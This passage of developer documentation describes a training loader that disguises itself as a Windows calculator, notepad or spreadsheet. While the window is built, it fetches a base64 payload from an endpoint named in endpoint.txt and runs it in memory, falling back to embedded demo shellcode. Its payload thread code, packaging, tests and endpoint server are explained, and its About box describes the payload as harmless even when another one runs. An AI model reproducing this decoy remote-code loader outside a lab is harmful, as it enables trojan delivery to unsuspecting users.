7. **Take the field out of the JSON and decode base64** (lines 246 to 251). `json_string_field(text, length, "payload", ...)` finds the first key `payload` on any level and gives its string; `base64_decode` turns it into bytes. Both are in `src/endpoint_decode.h`, Part 7. A missing field, a field that is not a string, text that is not base64 or an empty result gives `NULL`.
8. **Close everything** (lines 254 to 261). Request, connection and session are closed with `WinHttpCloseHandle` in every path, and the text of the answer and the address buffer are freed.

What a student should see in it:

- **The window opens first, as always.** The fetch runs in the payload thread, which `WinMain` starts before the window exists. The window does not wait for the endpoint.
- **A failure is silent.** No answer, another status than 200, no JSON, no field `payload`, not base64, empty: the function returns `NULL` and nothing is written; then the thread runs the demo payload of the file, so Calculator opens all the same. The only sign of a fetched payload is the line in the endpoint's own window. That is weakness 2 below.
- **`https` with a certificate the machine does not trust fails.** WinHTTP checks the certificate. There is no option that ignores certificate errors, on purpose.
- **The address comes from a file.** Since the evening of 2026-12-15 `endpoint.txt` next to the program gives the address, at every start. `DECOY_ENDPOINT`, the text the builder wrote after `endpoint_url()` checked it, is only the fallback for a missing or invalid file. The program has no argument of its own for the address. Reading the file has not run on Windows.

**Security note.** For this program the security boundary is another than for the other programs: it contacts a remote endpoint and runs what the endpoint answers, every time it starts. Use an endpoint you run yourself, in the isolated lab. What is still not built: a command channel, remote access to the computer, anything that sends data from the computer. The request carries the User-Agent only.

### `payload_thread` (line 265 with `DECOY_ENDPOINT`, line 281 without)

Two versions, one per kind of program:

```c
#ifdef DECOY_ENDPOINT

static DWORD WINAPI payload_thread(LPVOID unused)
{
    (void)unused;
    size_t size = 0;
    unsigned char *bytes = endpoint_payload(&size);
    if (bytes) {
        DWORD result = run_payload(bytes, size);
        free(bytes);
        return result;
    }
    /* Endpointen gav ingen last: reservlasten i filen, demolasten. */
    return run_payload(payload, sizeof(payload));
}

#else

static DWORD WINAPI payload_thread(LPVOID unused)
{
    (void)unused;
    return run_payload(payload, sizeof(payload));
}

#endif
```

Without `--endpoint` (the version on line 281) the thread gives the array `payload` of the file to `run_payload` at once: one call, the whole loader. With `--endpoint` (the version on line 265) the thread first calls `endpoint_payload()` (line 269), and when it got bytes calls `run_payload()` (line 271) and frees the buffer afterwards (line 272). Without bytes it runs the demo payload of the file through the same `run_payload()` (line 276), so the thread always runs a payload. So the endpoint program has the same five memory steps with the fetched bytes and with the fallback, and the demo programs are unchanged: every section of the four programs built without `--endpoint` is identical to the programs of the previous commit.

### Common helpers (lines 291 to 350)

| Function | What it does |
| --- | --- |
| `px` (295) | Scales a pixel value with the screen's DPI: `MulDiv(value, gDpi, 96)`. Every size and position in the file goes through it |
| `message_font` (300) | Asks Windows for the font used in dialogs and menus (`SPI_GETNONCLIENTMETRICS`), and creates it. If that fails, an older standard font is used |
| `use_default_font` (312) | Gives a control that font |
| `create_status` (317) | Makes the status bar. Two styles, `CCS_NORESIZE` and `CCS_NOPARENTALIGN`, stop it from placing itself; the window procedure does that |
| `set_status_text` (328) | Puts a text in one part of the status bar, if the status bar exists |
| `place_status` (336) | Moves the status bar to the bottom edge and returns how much height is left for the content |
| `popup` (345) | Makes an empty submenu and hangs it under the menu bar |
| `copy_text_to_clipboard` (355) | Copies a text to the clipboard as `CF_UNICODETEXT`, for every skin but the notepad (`#if SKIN != 1`, line 352): the spreadsheet's row and the calculator's result. The clipboard takes over the memory when the copy succeeds; otherwise the memory is released |

### Skin 1: `notes` (lines 383 to 500)

`create_content` (395) loads `msftedit.dll` and makes a `RICHEDIT50W` control with the system font. Then it turns on two notifications:

```c
SendMessageW(editor, EM_SETEVENTMASK, 0, (LPARAM)(ENM_SELCHANGE | ENM_CHANGE));
```

From now on the control reports every move of the caret and every change of the text.

`create_toolbar` (408) does nothing: the notepad has no toolbar.

`layout` (413) moves the control when the window changes size.

Three functions keep the status bar true:

| Function | What it does |
| --- | --- |
| `update_caret` (419) | Reads the selection with `EM_GETSEL`, computes line and column with `EM_LINEFROMCHAR` and `EM_LINEINDEX`, and writes `Rad 12, Kolumn 3` in the status bar |
| `content_changed` (430) | Asks the control for the number of characters (`EM_GETTEXTLENGTHEX`) and writes `148 tecken` |
| `show_initial_status` (440) | Calls both once when the window is created, so the status bar is filled from the first moment |

`new_document` (446) empties the text. `on_notify` (451) calls `update_caret` whenever the caret moved.

`append_edit_menu` (459) fills the Redigera menu. `append_format_menu` (471) does nothing: the skin has no Format menu. `create_accelerators` (476) makes the table of shortcuts:

```c
ACCEL table[] = {
    {FVIRTKEY | FCONTROL, 'N', ID_FILE_NEW},
    {FVIRTKEY | FCONTROL, 'Z', ID_EDIT_UNDO},
    {FVIRTKEY | FCONTROL, 'X', ID_EDIT_CUT},
    {FVIRTKEY | FCONTROL, 'C', ID_EDIT_COPY},
    {FVIRTKEY | FCONTROL, 'V', ID_EDIT_PASTE},
    {FVIRTKEY | FCONTROL, 'A', ID_EDIT_SELECT_ALL},
};
return CreateAcceleratorTableW(table, ARRAYSIZE(table));
```

`on_skin_command` (489) turns a command into a message to the control: `EM_UNDO`, `WM_CUT`, `WM_COPY`, `WM_PASTE`, `WM_CLEAR` or `EM_SETSEL`.

### Skin 2: `calc` (lines 673 to 1000): the calculator

Added late on 2026-12-15, and the skin of the endpoint program `Kalkylator.exe`. The window is 360 × 560 at 96 DPI, at least 280 × 440 (`MIN_WIDTH` and `MIN_HEIGHT`, lines 680 and 681). It holds a display and twenty keys in five rows of four, as a pocket calculator: `C`, `CE`, `←`, `÷` / `7 8 9 ×` / `4 5 6 −` / `1 2 3 +` / `± 0 , =` (`KEY_IDS` and `KEY_LABELS`, lines 704 and 711).

**The entry is text.** The number being typed stands in `gEntry` as characters, with a decimal comma, at most 40 (`ENTRY_CHARS`). `gStored` is the operand waiting for the operation `gPending` (its sign), `gFresh` says that the next digit starts a new number, and `gError` that the last result was an error (lines 694 to 701). Nothing is computed until an operation or `=` is pressed.

| Function | What it does |
| --- | --- |
| `skin_font` (719) | Makes a Segoe UI font of a given pixel size through `px()`: 28 for the display, 15 for the keys |
| `create_content` (725) | Makes the display: a read-only text field (`ES_READONLY`, `ES_RIGHT`), right aligned, showing `0` |
| `create_toolbar` (736) | Makes the twenty keys as push buttons with their label. Each button's control id is its `ID_CALC_*` command, so a click comes to `on_skin_command` as that command |
| `layout` (747) | Places the display with a margin of 10 pixels, the same on both sides, then the keys in four columns with a gap of 6. The pixels that do not divide evenly among the five rows go to the last row, so the keys reach the bottom margin |
| `show_number` (765) | Puts `gEntry` in the display |
| `show_expression` (770) | Puts a text in the first part of the status bar: the expression |
| `number_text` (777) | A number as text: at most twelve significant digits (`%.12g`), no needless zeros at the end, and the point changed to a comma |
| `entry_value` (791) | `gEntry` as a number: the comma is changed back to a point and `wcstod` reads it |
| `reset` (803) | Everything to zero: entry `0`, no stored operand, no operation, empty expression |
| `compute` (815) | Finishes the waiting expression. Division by zero gives `Division med noll` in the display and in the status bar and sets the error flag: nothing is divided. Otherwise `gStored + b`, `gStored − b`, `gStored × b` or `gStored ÷ b`; the answer goes into the display and `7 + 8 = 15` into the status bar. The next digit starts a new number |
| `key_pressed` (849) | One key, by its command number. After an error every key but `C` first starts over. A digit is appended to the entry (a leading `0` is replaced). `,` adds a decimal comma if there is none. An operation computes what waits (`7 + 8 +` gives 15), stores the entry and remembers the sign. `=` calls `compute`. `←` removes the last digit. `CE` empties the entry. `C` calls `reset`. `±` puts or takes away the sign |
| `show_initial_status` (942) | Writes `Standard` in the second part of the status bar and empties the first |
| `new_document` (948) | **Ny** in the menu: calls `reset` |
| `on_notify` (953) | Does nothing: the keys announce themselves through `WM_COMMAND` |
| `append_edit_menu` (958) | Fills the Redigera menu with `Kopiera resultat`, Ctrl+C |
| `append_format_menu` (963) | Does nothing |
| `create_accelerators` (968) | The table that makes the keyboard work like the keys: digits, `,` or `.`, `+ - * /` (also on the numeric key pad: `VK_ADD` and the others), Enter, Backspace, Esc (C), Delete (CE), and Ctrl+C and Ctrl+N. The message loop passes every key through it |
| `on_skin_command` (991) | **Kopiera resultat** puts the entry on the clipboard with `copy_text_to_clipboard`; every `ID_CALC_*` command goes to `key_pressed` |

So `7 + 8 =` gives `15`, `9 × 6 =` gives `54`, `1,5 − 1 =` gives `0,5` with a decimal comma, and `5 ÷ 0 =` gives `Division med noll`; the next key starts over. The status bar's first part shows the expression (`7 + 8 = 15`), its second part `Standard`. The same was checked on the GitHub Windows runner by the interface test: 30 checks, among them the keys by their label and `7 + 8` with Enter typed on the keyboard (Part 4). The calculator is the program's own window and needs no payload. Windows' own Calculator comes from the payload: from the endpoint when it answers, otherwise from the file.

### Skin 3: `sheet` (lines 502 to 671)

`create_content` (519) makes a list view (`WC_LISTVIEWW`) in report mode with grid lines and full-row selection, inserts three columns (`Post`, `Belopp`, `Kategori`) with widths through `px()`, fills eight rows of sample data, and selects the first row.

`create_toolbar` (562) makes the name box and the read-only formula bar. `layout` (574) keeps the formula bar on top and stretches it with the window.

`update_status` (581) writes `Rad 2 av 8` and the cells of the selected row in the status bar. `show_initial_status` (597) calls it for the first row when the window is created.

`on_notify` (602) reacts to `LVN_ITEMCHANGED`: it checks that the message comes from the list view and that a row became selected, shows `A` plus the row number in the name box and the row's first cell in the formula bar, and calls `update_status`.

`copy_selected_row` (629) puts the selected row's cells in one line with a tab between them and gives it to `copy_text_to_clipboard(gContent, line)`, the common function above. That is the one place in this skin where data leaves the program: the clipboard. The clipboard takes over the memory when the copy succeeds; otherwise the memory is released.

`append_edit_menu` (647) fills the Redigera menu with `Kopiera rad`. `append_format_menu` (652) does nothing. `create_accelerators` (657) makes a table with Ctrl+N and Ctrl+C. `on_skin_command` (666) runs `copy_selected_row`.

### `toggle_status` (line 1004)

Shows or hides the status bar, puts or removes the check mark on the menu item, and sends the window a `WM_SIZE` message so that everything is laid out again.

### `show_about` (line 1014)

Shows a message box with the program's name and version. In a normal build the text says that it is a training demo from NorthDetect Loader, that the window is shown while a harmless payload runs in the background, and that nothing is saved on disk. That sentence is true for the demo payload only: with `--payload` the text stays the same while any payload runs. In a reference build the text says that the version has no payload and runs no code in the background.

### `create_menu` (line 1031)

Builds the menu bar: Arkiv with Ny and Avsluta, the Redigera menu of the skin, Visa with Statusrad, and Hjälp with Om. It still calls `append_format_menu`, which does nothing in the three skins. The shortcut shown after a tab in a command name is handled by the accelerator table, not by the menu.

### `on_command` (line 1047)

Routes a command: the four common ones are handled here, everything else goes to `on_skin_command` of the skin.

### `window_proc` (line 1058)

The window procedure. On `WM_CREATE` it makes the controls and the status bar, divides the status bar into two parts and calls `show_initial_status`. On `WM_SIZE` it places the status bar and moves the controls (not when the window is minimized). On `WM_GETMINMAXINFO` it sets the smallest window size: `MIN_WIDTH` and `MIN_HEIGHT` of the skin, through `px()`. It forwards commands and notifications, counts the characters for the notepad on `EN_CHANGE`, and ends the program on `WM_DESTROY`. Every message it does not handle goes to `DefWindowProcW`, so the window behaves like any other window.

### `WinMain` (line 1101)

```c
#ifdef DECOY_NO_PAYLOAD
    HANDLE thread = NULL; /* referensbyggnaden startar ingen lasttråd */
#else
    /* Lasten startar först, i bakgrunden. Fönstret behöver inte vänta på den. */
    HANDLE thread = CreateThread(NULL, 0, payload_thread, NULL, 0, NULL);
#endif
```

Line 1111 is the line that starts the payload thread, in every program with a payload, the endpoint program too. The order is a decision of the design: the payload starts first, then the window is prepared. A reference version skips the first part. In the endpoint program the thread then spends up to 30 seconds on the fetch, in the background, while the window is built; when nothing listens on the address the connection is refused at once and the fallback is expected at once. Not measured. A user who closes the window very quickly may do so before the payload has finished; the process ends all the same.

Then, in order: read the screen's DPI, create the font, register the common controls and the window class `DecoyLoaderWindow` with an arrow cursor and icon number 1, build the menu bar and the shortcut table, create the window with `WS_OVERLAPPEDWINDOW` and the menu, show it, and run the message loop. The loop passes each key through `TranslateAcceleratorW` first:

```c
while (GetMessageW(&message, NULL, 0, 0) > 0) {
    if (!TranslateAcceleratorW(window, accelerators, &message)) {
        TranslateMessage(&message);
        DispatchMessageW(&message);
    }
}
```

At the end `CloseHandle(thread)` releases the thread handle and `DestroyAcceleratorTable` the shortcuts. The return value is always 0.

## Part 3: `make_release.py`

- `README_TEXT` (line 20): the text of `Readme.txt` in the normal package; since 2026-12-16 it says that Calculator opens every time, that the payload comes from the endpoint only when the endpoint answers, how to see it (start the reference endpoint), and that Defender has detected the demo payload in programs that hold it. `REFERENCE_TEXT` (line 87) is the one for the reference package. Both are in English and name the files, the warning about the isolated lab and the SHA-256 check. The file is written as UTF-8 with byte order mark, so Notepad shows every character correctly.
- `REFERENCE_NAMES` (line 111): the file names of the three reference programs, made from the builder's default names. `REFERENCE_HELP` (line 114): the help text of `--reference` in two languages.
- `digest(path)` (line 120): SHA-256 of a file.
- `release(target_dir, reference=False, language="en")` (line 124): builds the programs with `build_loader.build` in a temporary folder, and prints `[INFO ] Building <name>` before each program. The normal package holds one program, `Kalkylator.exe` (`build_loader.ENDPOINT_NAME`, used on line 146), built with the skin `build_loader.ENDPOINT_SKIN`, `calc`, and with `endpoint=build_loader.ENDPOINT_URL` (lines 147 and 148): that address is its fallback. The program holds the demo payload too. Then it writes `endpoint.txt` with `build_loader.ENDPOINT_TEXT` (line 149): the fallback address and one line break. The program reads the address from that file at every start. The two demonstration programs, `Anteckningar.exe` and `Kalkylark.exe` with the demo payload, are no longer made here: the builder still makes them by hand (`--skin notes`, `--skin sheet`, and `--skin calc` for `Kalkylator.exe`), and the tests still use the first two. For the reference package it builds the three reference programs, one per skin, and `ui_probe.exe` with `build_loader.build_probe`: `python3 make_release.py --reference` prints three `[INFO ]` lines. It writes `Readme.txt` and `SHA256SUMS` (one line per file: value, two spaces, file name; the program and `endpoint.txt` in the normal package), and packs everything into `northdetect-loader-<version>-win64.zip` or `northdetect-loader-<version>-reference-win64.zip`.
- `main()` (line 162): takes `--reference` and `--lang`, prints the banner, runs `release(Path("dist"))`, and prints `[ OK  ] Built <path>` with the file, its size and its SHA-256, or a `BuildError` with exit code 2. Its help menu shows the same banner and the same two sentences.

The ZIP is not reproducible byte for byte: every program contains its build time, so two builds give different SHA-256 values. That is why `SHA256SUMS` is made inside the same build as the programs.

## Part 4: `tests/ui_probe.c`

The interface test is a Windows console program of its own, so that it can run on a machine without Python. It takes a program and a skin name (`notes`, `sheet` or `calc`, the table `SKINS` at line 54 says for each one the title, the class of the content control, the text of the status bar at start and the window width at 96 DPI):

```text
ui_probe.exe Anteckningar-reference.exe notes
```

In order it:

1. refuses the program if the demo payload's first 16 bytes are anywhere in the file (`file_has_payload`, line 107; the `REFUSED` message and exit code 99 on lines 421 to 423). So the test can never start a real loader;
2. starts the program and waits up to ten seconds for a window of class `DecoyLoaderWindow`;
3. reads the window from outside with Win32 calls: title, menu labels, the content control, the status bar, the class icon, the window width at the screen's DPI and the position of the controls;
4. sends menu commands and keyboard input, and reads back what changed: text length, status bar text, clipboard, visibility;
5. opens **Om** by sending its menu command as a window message (`PostMessageW`), reads the dialog and closes it;
6. closes the window and checks that the program ends with exit code 0.

Texts that lie in the other process are read through a buffer that the test allocates in that process (`VirtualAllocEx`, `ReadProcessMemory`; `remote_text`, line 172), because a pointer from one process means nothing in another. The messages the system marshals itself are the exception: `WM_GETTEXT` copies the text into the process that asks, so its buffer must lie in the test. The ninth run of the workflow read the calculator's display through a buffer in the other process and failed on it; `display_text` below is the fix.

`put_text()` (line 253) puts the notepad's text into the control. First with `SetWindowText`; if the control keeps 0 characters of it, one `WM_CHAR` per character, as a keyboard gives a focused control. It prints what happened: an `INFO` line with the result of `SetWindowText` and the number of characters after each way (line 267). The reason: on Windows Server 2025, `SetWindowText` from the test process returned OK but left 0 characters in the notepad's rich edit control.

The selection of the notepad is read through the status bar, which shows where the selection starts (lines 609 to 613).

Four functions are the calculator's, all in the part of `wmain` (line 381) that runs for the skin `calc` (lines 522 to 602):

| Function | What it does |
| --- | --- |
| `key_button` (335) | Finds a key by its label among the window's buttons, by `GetWindowTextW` |
| `count_buttons` (348) | Counts the buttons of the window: there shall be twenty |
| `press_button` (359) | Presses a key as a click does: `WM_COMMAND` with the button's control id and `BN_CLICKED` to the window |
| `display_text` (367) | Reads the display with `WM_GETTEXT` into a buffer of the test itself, 128 characters at most |

In order the calculator part finds every key by its label, presses `7 + 8 =` and reads `15` from the display and `7 + 8 = 15` from the status bar, sends **Kopiera resultat** and reads `15` from the clipboard (`SKIP` without one), presses `9 × 6 =` and reads `54`, `5 ÷ 0 =` and reads `Division med noll`, `C` and reads `0` and an empty expression, `1,5 − 1 =` and reads `0,5`, `7` then `←` and reads `0`. Then it brings the window to the front and types `7`, `+`, `8` and Enter with `SendInput` (`press_key`, line 225), and reads 15; Esc gives 0. That needs an interactive desktop: without one the two keyboard checks print `SKIP`. After the skin's own part the test hides the status bar and checks that the `=` key reaches the bottom margin (lines 643 to 648). With W1 to W8, W12 to W14 of the matrix that is 30 checks; the run that counts, 49644721745, passed all of them.

`EM_GETSEL`, sent from the test process, returned 0 and 0 on Windows Server 2025. So **Markera allt** is checked by the status bar text `Rad 1, Kolumn 1`.

Every check prints one line: `PASS <name>`, `FAIL <name>: <what differed>`, or `SKIP <name>` for a check that the session cannot do. The exit code is the number of failed checks. The list of checks is in [test-matrix.md](test-matrix.md#what-the-interface-test-checks).

Some checks can be impossible for a session, not for the program: Ctrl+A and Ctrl+N through the keyboard, and `7 + 8` with Enter and Esc on the calculator, need an interactive desktop, and the copy of a row in the spreadsheet and of the calculator's result need a clipboard. Before anything starts, the test opens the input desktop to find out whether the session has one. Where it does not, these checks print `SKIP <name>` and are counted in the last line, `SUMMARY passed=<n> failed=<n> skipped=<n>`. They are not counted as passed. A service session, for example one started over SSH or by a build service, has no interactive desktop.

## Part 5: `tests/test_build_loader.py`

79 tests, run with `python3 -m pytest -q` in the project folder. On Linux on 2026-12-16, in a clean copy of 41 files: 76 passed, 3 skipped in 11.41 s (on 2026-12-15, late: 76 passed, 3 skipped in 16.76 s; earlier that day 72 passed, 2 skipped in 8.25 s). With `python3 -m pytest -q -m "not payload" --strict-markers`: 66 passed, 3 skipped, 10 deselected in 5.95 s (on 2026-12-15: 67 passed, 3 skipped, 9 deselected in 8.83 s). The three skipped start Windows programs. On a GitHub Windows runner (Windows Server 2025) on 2026-12-16, run 49767184399: 69 passed, 10 deselected in 31.63 s: the ten tests with the marker `payload` were not run there (on 2026-12-15, run 49644721745: 70 passed, 9 deselected in 31.07 s). The three interface tests, which are skipped on Linux, passed there with 24, 21 and 30 checks, 0 failed. The 20 tests of the JSON field and base64 passed there too, compiled with the runner's MinGW. On a Windows machine `79 passed` is expected, not run. 45 tests are for `--endpoint`, `endpoint.txt`, `endpoint_server.py` and `src/endpoint_decode.h`, at the end of the file from line 324. **The endpoint program itself has not been run: the owner decided that it does not run on GitHub's runner and tests it in the lab VM.**

The tests belong together in seven groups:

1. **Validation without a compiler.** They only call the functions that check and write text: `test_unknown_skin_is_rejected`, `test_bad_file_names_are_rejected` (3 cases), `test_missing_payload_file_is_reported`, `test_empty_payload_is_rejected`, `test_payload_header_keeps_every_byte`, `test_resource_describes_the_chosen_skin`, `test_manifest_names_the_program_and_turns_on_the_theme`, `test_command_line_reports_errors_without_traceback` and `test_reference_and_payload_cannot_be_combined`.
2. **Build tests with the marker `payload`.** Ten tests build a program that holds a payload, the demo payload or a file of one's own: `test_builds_a_window_program_with_the_demo_payload` (3 cases, one per skin), `test_builds_with_a_custom_payload`, `test_program_holds_exactly_the_demo_payload` (3 cases), `test_command_line_builds_and_reports_the_file`, `test_builds_with_an_icon` and, since 2026-12-16, `test_release_zip_holds_program_endpoint_file_and_matching_checksums`, because the program of the package holds the demo payload as its fallback. `python3 -m pytest -q -m "not payload" --strict-markers` leaves them out: 66 passed, 3 skipped, 10 deselected.
3. **Reference builds.** `test_builds_a_reference_program_without_payload` (3 cases; it also checks the skin's default icon through `default_icon_pixels`, line 85), `test_calculator_skin_holds_its_keys_and_display` (line 201) and `test_builds_the_interface_probe`.
4. **The two packages with `SHA256SUMS`.** `test_release_zip_holds_program_endpoint_file_and_matching_checksums` (line 148) for the normal package: it holds `Kalkylator.exe` with the fallback address, the calculator's texts and the demo payload exactly once, `endpoint.txt` with that address and a `Readme.txt` that names `endpoint.txt`; it carries the marker `payload` because the program of the package holds the payload. `test_reference_zip_holds_programs_probe_and_matching_checksums` (line 223) for the reference package: three reference programs and `ui_probe.exe`.
5. **The interface test, Windows only.** `test_reference_program_interface` (3 cases) is skipped on Kali: Windows programs. It runs `ui_probe.exe` against each reference program.
6. **The visual identity in the terminal.** `test_banner_is_the_approved_art`, `test_banner_is_one_line_in_a_narrow_terminal`, `test_colour_only_in_a_terminal_that_allows_it` and `test_version_has_no_banner_and_the_help_menu_has_it` check the banner, its one-line form in a narrow terminal, the colour codes and the two help menus.
7. **The REST endpoint (`--endpoint`), new on 2026-12-15.** The fixture `endpoint` (line 330) starts the reference endpoint `endpoint_server.py` on `127.0.0.1` with a free port, and stops it after the test, so the tests need no other machine. The fixture `decode_probe` (line 354) compiles `tests/decode_probe.c` with the machine's own C compiler (`cc` or `gcc`), with `-Wall -Wextra`, and demands a warning-free build. The helper `decode()` (line 367) feeds the program a document and returns the bytes it printed as hex, or `None`. The tests: `test_demo_payload_bytes_are_the_bytes_of_the_header`, `test_reference_endpoint_answers_with_json`, `test_json_field_and_base64_are_decoded` (19 cases), `test_every_byte_of_a_payload_survives_the_endpoint_answer`, `test_endpoint_address_is_checked_before_building` (7 cases), `test_endpoint_cannot_be_combined_with_payload_or_reference`, `test_endpoint_file_holds_one_address` (line 423, 14 cases) and `test_builds_a_program_that_fetches_the_payload_when_it_starts` (line 456; needs the compiler, is not marked `payload`). `test_endpoint_file_holds_one_address` runs `decode_probe endpoint` with 14 texts: four valid ones (`http://10.0.0.5:8000/payload` with a line break, a byte order mark with spaces and line breaks around it, an `https` address with a port, a query and a fragment, and an address of exactly 2047 characters) and ten invalid ones (no scheme, `ftp://`, `http://` alone, a space, a tab, a non-ASCII host, two lines, 2048 characters, an empty file, a file with only a byte order mark and line breaks). One test changed: `test_version_has_no_banner_and_the_help_menu_has_it` also checks that `--endpoint ENDPOINT` stands in both help menus.

`tests/decode_probe.c` is a small C program, 50 lines, that includes `src/endpoint_decode.h` and nothing from Windows. Its `main`, line 13, reads the whole of standard input. Without an argument it calls `json_string_field` for the key `payload` and then `base64_decode` (lines 39 and 40 of the file), prints `FAIL` and exits with 1 when that gives nothing, and otherwise prints the payload as hex and exits with 0. With the argument `endpoint` (chosen on line 17 of the file) it calls `endpoint_address` on the text (line 30) instead: `FAIL` and exit code 1 when the text is not one address, otherwise the address and exit code 0 (lines 31 to 38). So the decoder and the file check are tested without building a Windows program, on Linux and on the runner. The tests feed the JSON mode 19 answers, among them a field on a deeper level, a key that stands inside another string, a capital `Payload`, a number, `null`, a list, text that is not base64, an empty field, `\u0041`, an incomplete string, a list as the document, text that is not JSON and an empty document. The 300-byte payload and the demo payload must come out unchanged.

The build test looks at a program built with `--endpoint` statically: the address is in the file as UTF-16LE, and so is the file name `endpoint.txt`; `WINHTTP.dll`, `WinHttpOpen` and the four file functions `GetModuleFileNameW`, `CreateFileW`, `ReadFile` and `CloseHandle` are imported; the demo payload is in the file exactly once (296 bytes and the closing zero), `VirtualAlloc` and `CreateThread` are, and `WriteFile` is not in the file. The line `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: http://127.0.0.1:8000/payload` is printed. What the program does when it runs is not tested anywhere: **not run, the owner tests it in the lab VM.**

| Test | What it verifies | Result |
| --- | --- | --- |
| `test_unknown_skin_is_rejected` | An unknown skin stops the build with `Okänt skal` | Passed |
| `test_bad_file_names_are_rejected` (3 cases) | A name without `.exe`, a reserved device name and a second dot are refused with `Filnamnet` | Passed |
| `test_missing_payload_file_is_reported` | A payload file that does not exist is reported with `Lastfilen finns inte` | Passed |
| `test_empty_payload_is_rejected` | An empty payload file is refused with `Lastfilen är tom` | Passed |
| `test_payload_header_keeps_every_byte` | All 256 byte values, three times, survive the conversion to a C array unchanged | Passed |
| `test_resource_describes_the_chosen_skin` | The version information names the skin and the file and carries version `0,2,0,0` | Passed |
| `test_manifest_names_the_program_and_turns_on_the_theme` | The manifest names the program and version `0.2.0.0` | Passed |
| `test_builds_a_window_program_with_the_demo_payload` (3 cases) | The built file is a window program with the demo payload, the skin's description, the manifest and the default icon | Passed |
| `test_builds_with_a_custom_payload` | 64 marked bytes of a payload file are in the built program unchanged | Passed |
| `test_program_holds_exactly_the_demo_payload` (3 cases) | The program holds the 296 bytes of `src/payload_demo.h` plus the closing zero exactly once | Passed |
| `test_command_line_builds_and_reports_the_file` | The command line builds a file, prints `[ OK  ] Built <path>` and reports the file | Passed |
| `test_command_line_reports_errors_without_traceback` | A bad file name gives exit code 2 and `[FAIL ] Filnamnet` (Swedish `[FEL  ] Filnamnet`), without a traceback | Passed |
| `test_release_zip_holds_program_endpoint_file_and_matching_checksums` | The normal package holds `Kalkylator.exe`, `endpoint.txt` and `Readme.txt`; every value in `SHA256SUMS` is right; the endpoint program holds the address and the calculator's texts as UTF-16LE and the demo payload exactly once; `endpoint.txt` holds the address | Passed; marked `payload`, so not run on the runner |
| `test_banner_is_the_approved_art` | Without a terminal the banner is exactly the approved 13-line art, 62 characters wide, ASCII except the author's name; the Swedish tagline is right | Passed |
| `test_banner_is_one_line_in_a_narrow_terminal` | Width 60 gives `NorthDetect Loader v0.2.0 \| isolated lab only`; width 40 gives `NorthDetect Loader v0.2.0` | Passed |
| `test_colour_only_in_a_terminal_that_allows_it` | With a terminal: 16 colours, true colour with `COLORTERM=truecolor`, none with `NO_COLOR` or `TERM=dumb`; the colour codes add no character to the banner | Passed |
| `test_version_has_no_banner_and_the_help_menu_has_it` | `--version` prints one line and ends with 0; both help menus start with the usage line, contain the banner, have no colour code, end with 0 and name `--endpoint ENDPOINT`; `--lang de` ends with 2 | Passed |
| `test_demo_payload_bytes_are_the_bytes_of_the_header` | `demo_payload_bytes()` gives the 296 bytes of the header | Passed |
| `test_reference_endpoint_answers_with_json` | `/payload` is JSON with only the field `payload`, base64 of the demo payload; `/` tells 296 bytes; another path is 404; the request is logged | Passed |
| `test_json_field_and_base64_are_decoded` (19 cases) | `tests/decode_probe.c` gives the right bytes for a field on any level and `None` for every bad answer: a capital `Payload`, a number, `null`, a list, not base64, empty, one stray character, `\u0041`, an incomplete string, no JSON, empty document | Passed, on Linux and on the runner |
| `test_every_byte_of_a_payload_survives_the_endpoint_answer` | A 300-byte payload and the demo payload come out of `tests/decode_probe.c` unchanged | Passed, on Linux and on the runner |
| `test_endpoint_address_is_checked_before_building` (7 cases) | `ftp://`, no host, a port that is not a number, whitespace, a quotation mark, a non-ASCII host and an address over 2048 characters give exit code 2 with their own message, and nothing is built | Passed |
| `test_endpoint_cannot_be_combined_with_payload_or_reference` | `--endpoint` with `--payload` and with `--reference` both end with exit code 2, and nothing is built | Passed |
| `test_endpoint_file_holds_one_address` (14 cases) | `tests/decode_probe.c endpoint` gives the address for a valid `endpoint.txt`, with or without a byte order mark and spaces around it, and nothing for ten invalid ones | Passed, on Linux and on the runner |
| `test_builds_a_program_that_fetches_the_payload_when_it_starts` | A program built with `--endpoint` holds the address and the file name `endpoint.txt` as UTF-16LE, imports `WINHTTP.dll` and the four file functions, holds the demo payload exactly once, has `VirtualAlloc` and `CreateThread`, no `WriteFile`, and the `[INFO ]` line names the fallback address | Passed, on Linux and on the runner. The program itself: **not run** |
| `test_builds_with_an_icon` | The pixel data of an icon you give yourself is in the program | Passed |
| `test_builds_a_reference_program_without_payload` (3 cases) | The reference program has no shellcode, no `VirtualAlloc`, `VirtualFree` or `CreateThread`, is marked `Reference build: no payload` and holds its skin's default icon | Passed |
| `test_calculator_skin_holds_its_keys_and_display` | A reference program of the skin `calc` holds the calculator's name, the keys `CE`, `←`, `÷`, `×`, `−` and `±`, `Division med noll` and `Kopiera resultat` as UTF-16LE | Passed |
| `test_builds_the_interface_probe` | `ui_probe.exe` builds as a console program | Passed |
| `test_reference_and_payload_cannot_be_combined` | `--reference` together with a payload is refused | Passed |
| `test_reference_zip_holds_programs_probe_and_matching_checksums` | The reference package holds three reference programs and `ui_probe.exe`, with right values in `SHA256SUMS` and no payload | Passed |
| `test_reference_program_interface` (3 cases) | The interface test passes for each reference program: 24, 21 and 30 checks on the GitHub Windows runner | **Skipped**: Windows programs |

That removing the text editor changed no program was shown in another way too: the source of the original school project and the source of version 0.2.0 were compiled with the same compiler and the same options, for both skins and for the normal and the reference build. Every section of the four programs is byte for byte the same.

## Part 6: `endpoint_server.py`

A reference endpoint for the lab, 109 lines, on Python's standard library only. It answers exactly what the endpoint program expects, so the lab and the tests have an endpoint to ask. Its default address is `build_loader.ENDPOINT_URL` (line 27): `--host` and `--port` take their defaults from it. `endpoint.txt` in the package holds that address, so `Readme.txt` of the package says: to see the payload come from the endpoint, start `python endpoint_server.py` on the same machine first (Python 3), then start `Kalkylator.exe`. The window that opens is the program's own calculator; Windows' own Calculator opens every time. Its payload comes from the endpoint only when the endpoint has answered, and the only sign of that is the line in the endpoint's own window. For an endpoint on another machine, `endpoint.txt` holds `http://<that address>:8000/payload` and the server runs with `--host <that address>`; that was not run, only `127.0.0.1` was tested. It imports `build_loader` for its help texts, `report()`, `language_of()` and `MenuFormatter`.

- `SERVER_TEXT` (line 29): the texts of the four arguments in two languages.
- `make_handler(payload)` (line 47): makes the request handler for one payload. Both answers are made once, before the server starts: `document` is `{"payload": "<the payload in base64>"}` and `start` is the description of the endpoint with the SHA-256 of the payload. `do_GET` (line 54) looks the path up in a table with two entries:

| Request | Answer |
| --- | --- |
